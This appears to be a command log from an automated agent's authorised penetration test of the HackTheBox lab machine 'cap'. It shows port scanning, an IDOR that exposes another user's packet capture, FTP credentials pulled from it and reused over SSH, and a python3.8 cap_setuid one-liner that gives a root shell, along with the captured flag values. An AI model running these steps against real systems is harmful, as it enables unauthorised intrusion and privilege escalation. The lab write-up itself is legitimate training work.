# Commands and tools — HackTheBox lab 10.129.8.141 (`cap`), 2026-12-24

Everything below was executed by ARTEX workers inside the sandbox, with all
target traffic forced through the ARTEX egress proxy/SOCKS tunnel
(`artex-egress-3:1080` HTTP CONNECT or SOCKS5). The complete chronological
command log (230 worker tool calls, verbatim commands + results) is
`REPORT.md` Appendix A; this file is the curated working set.

## Tools used

| Tool | Where | Purpose |
|---|---|---|
| Bash (curl, ssh/sshpass, nc, tshark, getcap, python3) | worker sandbox | all interactive exploitation |
| `nmap` TCP connect scan (ARTEX task-proxy wrapper) | via egress proxy | full-port discovery |
| `RawHTTP` raw_wire | worker tool | host-header/vhost probes, exact requests |
| `record_coverage` / `record_fact` / `report_finding` | ARTEX agent tools | coverage ledger, negatives, findings |
| tshark / file | worker sandbox | PCAP parsing, type confirmation |

## 1. Recon — full TCP connect scan (chunked through the proxy)

The worker has no raw sockets, so `nmap -sT` ran through the task proxy in
≤1024-port chunks (`-sU` is unsupported in this environment and stayed
untested — recorded as a coverage gap, not skipped silently):

```bash
nmap -sT -Pn -n -T4 --open -p 1-1024     -oN nmap_1_1024.txt      10.129.8.141
nmap -sT -Pn -n -T4 --open -p 1025-65535 -oN nmap_1025_65535.txt  10.129.8.141 2>&1
# repeated in $start-$end chunks of ≤1024 ports:
nmap -sT -Pn -n -T4 --open -p $start-$end -oN nmap_chunk_${start}.txt 10.129.8.141
```

Result: exactly 3 open TCP ports — 21/ftp, 22/ssh, 80/http (fact 229).

## 2. Web surface enumeration

```bash
curl -sS -i -m 20 http://10.129.8.141/                       # app fingerprint: gunicorn/Flask
for p in login logout admin upload whoami robots.txt sitemap.xml; do
  curl -sS -o /dev/null -w "%{http_code} /$p\n" http://10.129.8.141/$p   # all 404
done
# method matrix on the snapshot endpoints
for m in GET HEAD OPTIONS POST PUT DELETE PATCH; do
  curl -sS -o /dev/null -X $m -w "$m /data/0: %{http_code}\n" http://10.129.8.141/data/0
done
# vhost check via raw wire (destination pinned to the target, never Cloudflare)
RawHTTP raw_wire: request with "Host: cdnjs.cloudfla" vs "Host: cdnjs.cloudflare.com"
# canary parameter probes (injection sink check): 11 param names x /ip,/netstat, 0 reflections
```

## 3. V1 — IDOR discovery and proof (unauthenticated)

```bash
# which snapshot id does an anonymous client get?
curl -sS -i http://10.129.8.141/capture        # 302 -> Location: http://10.129.8.141/data/1

# id sweep: the authz boundary is inconsistent
for i in 0 1 2 3 4 5 6 7 8 9 10; do
  curl -sS -o /dev/null -w "data/$i -> %{http_code} len:%{size_download} loc:%{redirect_url}\n" \
    http://10.129.8.141/data/$i
done
# data/0 -> 200 len:17147   (admin's snapshot!)
# data/1 -> 200 len:17144   (own)
# data/2..10 -> 302

# exfiltrate the admin PCAP
for i in 0 1; do
  curl -sS -m 20 -o pcap_$i -w "download/$i: %{http_code} size:%{size_download} type:%{content_type}\n" \
    http://10.129.8.141/download/$i
done
# download/0: 200 size:9935 type:application/vnd.tcpdump.pcap

# parse it: cleartext FTP session
file pcap_0
tshark -r pcap_0 -Y ftp -T fields -e ftp.request.command -e ftp.request.arg
# USER nathan / PASS <redacted> / SYST / PORT / LIST / TYPE I / RETR notes.txt / QUIT
```

## 4. V2 — credential validation and foothold

```bash
# FTP validation (anonymous refused 530, leaked creds accepted)
curl -sS "ftp://10.129.8.141/" --user "nathan:<redacted>"                    # 226, lists user.txt
curl -sS "ftp://10.129.8.141/user.txt" --user "nathan:<redacted>" -o user.txt -w "%{http_code} %{size_download}\n"
# → 226, 33 bytes  === user flag captured

# SSH reuse — exec mode; success attributable to the password alone
sshpass -p '<redacted>' ssh \
  -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/workspace/i236/known_hosts \
  -o PubkeyAuthentication=no -o PreferredAuthentications=password \
  -o ProxyCommand="nc -X 5 -x artex-egress-3:1080 %h %p" \
  -o ConnectTimeout=15 nathan@10.129.8.141 \
  'id; hostname; ls -la /home/nathan; cat /home/nathan/user.txt'
# uid=1001(nathan) gid=1001(nathan) groups=1001(nathan) / cap / user.txt: c316a75ace65bb31d7967cc5385c3816

# SSH reuse — interactive PTY through the CONNECT tunnel (corkscrew-style script)
sshpass -p '<redacted>' ssh -tt -o StrictHostKeyChecking=accept-new \
  -o PubkeyAuthentication=no -o PreferredAuthentications=password \
  -o ProxyCommand="python3 /workspace/i236/corkscrew.py 10.129.8.141 22" \
  nathan@10.129.8.141 'tty; sudo -S -l <<< <redacted>; ps aux'
# /dev/pts/0 ; "Sorry, user nathan may not run sudo on cap." ; no crontab for nathan
```

## 5. V3 — local enumeration and root escalation

```bash
# read-only local enum (inside the SSH session)
getcap -r / 2>/dev/null
# /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip   <- sole cap_setuid carrier
# /usr/bin/ping, traceroute6.iputils, mtr-packet, gst-ptp-helper = cap_net_* only (benign)

# GTFOBins cap_setuid → root (run as nathan; 2 of 2 sessions, one-shot + PTY)
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
# uid=0(root) gid=1001(nathan) groups=1001(nathan)
# ls -la /root   (drwx------ root:root)
# cat /root/root.txt   === root flag captured: 3aa528052739d2a79539791b1528c9eb
```

## Honesty notes (negatives that were recorded, not skipped)

- UDP scan (`nmap -sU`) unsupported in the sandbox environment → **untested**,
  recorded as a coverage gap (facts 225/226).
- No alternate auth surface exists: `/login`, `/admin`, `/upload`, `/whoami` all 404.
- Zero reflection on 22 canary parameter probes (11 params × `/ip`, `/netstat`)
  → no injection sink reachable through the only user-controlled inputs tested.
- `notes.txt` from the PCAP no longer exists on the FTP server (capture is
  historical); ids beyond 0–10 untested.
- `sudo` denied for nathan; no user crontab — V2's impact is bounded at user
  level by these negatives, not by assumption.
